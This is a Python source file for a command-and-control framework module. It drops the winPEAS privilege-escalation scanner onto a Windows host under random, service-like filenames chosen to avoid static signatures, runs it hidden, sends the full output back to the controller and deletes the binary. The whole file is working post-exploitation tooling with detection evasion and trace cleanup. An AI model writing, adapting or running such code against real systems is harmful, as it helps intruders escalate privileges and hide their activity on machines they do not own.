#!/usr/bin/env python3
# @arsenal: winPEASx64.exe
"""
C2 Arsenal Extension: WinPEAS full-scan wrapper.

Stages winPEASx64.exe under a dynamically generated, plausible filename,
runs it byte-based, returns the full raw output, and deletes the staged
binary unless KEEP_BINARY = True.

Design notes:
  - No text=True in subprocess: reader thread copies bytes and cannot
    crash on cp1252/UTF-8 mismatches.
  - _decode() tries utf-8 -> cp1252 -> latin-1 -> errors=replace.
  - dest_name is generated per run (os.urandom) to avoid static
    signatures and collisions when multiple agents stage in parallel.
  - arsenal_stage() returns the actual on-disk path; that value is
    what we execute and remove. No hardcoded staging paths.
"""

import json
import os
import random
import subprocess

KEEP_BINARY = False


def _decode(b: bytes) -> str:
    """Robust decoding: utf-8, cp1252, latin-1, finally errors=replace."""
    if not b:
        return ""
    for enc in ("utf-8", "cp1252", "latin-1"):
        try:
            return b.decode(enc)
        except UnicodeDecodeError:
            continue
    return b.decode("utf-8", errors="replace")


def _random_name(prefix: str, ext: str = ".exe") -> str:
    """Generate a plausible, unique staging filename.

    Prefix should blend with the target environment (svc/upd/drv/ms).
    Suffix comes from os.urandom so it is not predictable from time alone.
    """
    suffix = os.urandom(4).hex()          # 8 hex chars
    return f"{prefix}_{suffix}{ext}"


def main():
    bin_path = None
    dest_name = None
    proc = None
    try:
        prefix = random.choice(["svc", "upd", "drv", "ms"])
        dest_name = _random_name(prefix, ".exe")

        # C2 decides the staging directory; we only ask for the filename.
        bin_path = arsenal_stage("winPEASx64.exe", dest_name=dest_name)

        proc = subprocess.run(
            [bin_path],
            capture_output=True,          # bytes, NOT text=True
            timeout=300,
            creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
        )
        raw = _decode(proc.stdout) + "\n" + _decode(proc.stderr)
    except subprocess.TimeoutExpired:
        print(json.dumps({
            "error": "winPEAS timed out after 300s",
            "staged_as": dest_name,
            "staged_at": bin_path,
        }))
        return
    except Exception as e:
        print(json.dumps({
            "error": f"winPEAS execution failed: {e}",
            "staged_as": dest_name,
            "staged_at": bin_path,
        }))
        return
    finally:
        if bin_path and not KEEP_BINARY:
            try:
                os.remove(bin_path)
            except Exception:
                pass

    if len(raw) <= 1:
        print(json.dumps({
            "error": "winPEAS produced no readable output",
            "hint": "reader-thread or encoding failure — verify "
                    "capture_output without text=True and _decode() usage",
            "exit_code": proc.returncode if proc else None,
            "staged_as": dest_name,
            "staged_at": bin_path,
        }))
        return

    print(json.dumps({
        "tool": "winpeas",
        "exit_code": proc.returncode,
        "staged_as": dest_name,     # what we asked for
        "staged_at": bin_path,      # what C2 actually used
        "raw_size": len(raw),
        "output": raw,
    }, ensure_ascii=False))


if __name__ == "__main__":
    main()